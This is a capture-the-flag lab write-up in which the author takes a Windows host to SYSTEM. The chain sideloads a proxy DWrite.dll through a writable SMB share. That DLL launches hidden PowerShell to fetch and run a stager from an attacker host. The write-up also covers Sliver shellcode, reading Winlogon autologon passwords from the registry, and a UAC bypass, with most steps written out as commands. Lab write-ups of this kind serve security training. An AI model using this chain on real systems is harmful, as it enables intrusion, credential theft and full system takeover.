# Sideload Writeup

**Target:** 10.1.161.209 (EC2AMAZ-KQH42LS)
**Goal:** Obtain initial access and elevate to SYSTEM.

The target exposed SMB and RDP. Supplied credentials for `jade.moreno` gave write access to the `IT` share, which contained `RDCMan.exe`. A proxy `DWrite.dll` was placed beside `RDCMan.exe` to sideload a Sliver stager. The resulting shell ran as `lewis.hopkins`. A Sliver UAC bypass extension then launched the same stager as SYSTEM.

## 1. Recon

Connected to the lab VPN using the provided profile and scanned the target. Only SMB and RDP were open.

    sudo openvpn --config challenge_lab_sidelo.ovpn
    nmap -Pn -p 80,443,445,3389,5985,5986 --open 10.1.161.209

![Nmap scan of the target](images/01-recon.png)

## 2. SMB Enumeration

Authenticated to SMB with the supplied account `jade.moreno:Winter2026`. The `IT` share was readable and writable.

    smbclient -L //10.1.161.209 -U 'jade.moreno%Winter2026'
    smbclient //10.1.161.209/IT -U 'jade.moreno%Winter2026' -c 'ls'

The share contained `RDCMan.exe`, `Eula.txt`, and `admins.txt`. A scheduled task runs `RDCMan.exe` from this directory every two minutes. Because `DWrite.dll` is loaded from the executable directory before `System32`, the writable share provides a DLL sideloading path.

![SMB share enumeration](images/02-smb.png)

## 3. Payload Build

A proxy `DWrite.dll` was built with two actions:

- Export and forward `DWriteCreateFactory` to the real `C:\Windows\System32\DWrite.dll`.
- In `DllMain`, spawn PowerShell hidden to download `stager.exe` and run it from `C:\Windows\Temp`.

The proxy export uses the linker pragma:

    #pragma comment(linker,
      "/export:DWriteCreateFactory=C:\\Windows\\System32\\DWrite.DWriteCreateFactory,@1")

The payload thread starts the stager:

    powershell -WindowStyle Hidden -Command
      "Invoke-WebRequest http://10.200.150.240/stager.exe
       -OutFile C:\Windows\Temp\stager.exe;
       Start-Process C:\Windows\Temp\stager.exe"

The stager is a small WinINet executable. It downloads `shellc.bin`, allocates RWX memory with `VirtualAlloc`, reads the full response into it, and calls the buffer. Both files were compiled as GUI or DLL artifacts so no console window appears.

    x86_64-w64-mingw32-gcc -shared -o DWrite.dll DWrite.c -s
    x86_64-w64-mingw32-gcc -mwindows -o stager.exe stager.c -lwininet -s

![Proxy DLL and stager build](images/03-payload-build.png)

## 4. Shellcode and Hosting

Sliver generated amd64 Windows shellcode for an mTLS listener on `10.200.150.240:443`. A Python HTTP server on port 80 hosted both `stager.exe` and `shellc.bin`.

    sliver > generate --mtls 10.200.150.240:443 --os windows --arch amd64 \
             --format shellcode --shellcode-encoder none --save /tmp/shellc.bin
    sliver > mtls --lhost 10.200.150.240 --lport 443
    python3 -m http.server 80 --directory /tmp

![Sliver listener and HTTP server](images/04-listener-http.png)

## 5. Delivery and Trigger

Uploaded `DWrite.dll` to the `IT` share next to `RDCMan.exe`. On the next scheduled task run, the target requested `stager.exe` and then `shellc.bin`.

    smbclient //10.1.161.209/IT -U 'jade.moreno%Winter2026'
    smb: \> put /tmp/DWrite.dll DWrite.dll

![SMB upload and HTTP callbacks](images/05-delivery-trigger.png)

## 6. Initial Access as lewis.hopkins

The stager connected back to the mTLS listener and produced Sliver session `1beec400` as `lewis.hopkins`. The user flag was read from the user desktop.

    cat C:/Users/lewis.hopkins/Desktop/user.txt

User flag: `847bff66fe8d0575e49efd5d05ea****`

![Sliver session as lewis.hopkins and user flag](images/06-initial-shell.png)

## 7. Winlogon Autologon Credentials

The Winlogon autologon values were enumerated from the Sliver session. `DefaultUserName` was `lewis.hopkins` and `DefaultPassword` was stored as a readable string. The recovered password also authenticated over SMB and RDP.

    registry read --hive HKLM \
      "SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\DefaultUserName"
    registry read --hive HKLM \
      "SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\DefaultPassword"

Recovered password: `ZXJtYWhnZXJkYmx123`

![Winlogon autologon registry values](images/07-winlogon.png)

## 8. UAC Bypass Preparation

The session was a local administrator running at medium integrity. To execute a payload as SYSTEM, the `SspiUacBypass` BOF extension was used with the `coff-loader` dependency.

`stager.exe` was uploaded to `C:\IT\stager.exe` so it was reachable from the share, and `coff-loader` was installed through Armory.

    smbclient //10.1.161.209/IT -U 'jade.moreno%Winter2026' \
      -c 'put /tmp/stager.exe stager.exe'
    sliver > armory install coff-loader

![Uploading stager to IT and installing coff-loader](images/08-uac-setup.png)

## 9. UAC Bypass Execution

`SspiUacBypass` forged a network authentication token through SSPI datagram contexts, impersonated it, and used `CreateSvcRpc` to create a temporary service. The service executed `C:\IT\stager.exe` as SYSTEM.

    SspiUacBypass --file_to_execute "C:\IT\stager.exe"

![SspiUacBypass execution output](images/09-uac-execute.png)

## 10. SYSTEM Access and Root Flag

A second Sliver session, `b4b804bd`, connected from `C:\IT\stager.exe`. The token was `NT AUTHORITY\SYSTEM`, and the root flag was read from the Administrator desktop.

    whoami
    cat C:/Users/Administrator/Desktop/root.txt

Root flag: `714d5b3199aba579761d0f3c4d2b****`

![SYSTEM session and root flag](images/10-system-root.png)

## Flags

- User flag: `847bff66fe8d0575e49efd5d05ea****`
- Root flag: `714d5b3199aba579761d0f3c4d2b****`
